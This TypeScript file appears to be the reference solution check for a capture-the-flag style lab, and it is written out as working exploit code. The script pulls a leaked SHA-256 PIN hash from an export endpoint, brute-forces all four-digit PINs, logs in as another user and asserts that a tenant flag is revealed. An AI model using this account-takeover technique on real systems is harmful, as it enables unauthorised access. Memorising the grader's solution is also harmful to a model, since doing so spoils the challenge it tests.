import { assert, type Ctx } from '../../cli/harness.ts';
import { createHash } from 'node:crypto';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const hash = (await c.get('/api/export')).json().users[0].hash;
  const pin = Array.from({ length: 10_000 }, (_, i) => String(i).padStart(4, '0')).find(
    (p) => createHash('sha256').update(p).digest('hex') === hash,
  )!;
  const r = await c.post('/api/login', { user: 'morgan', pin });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
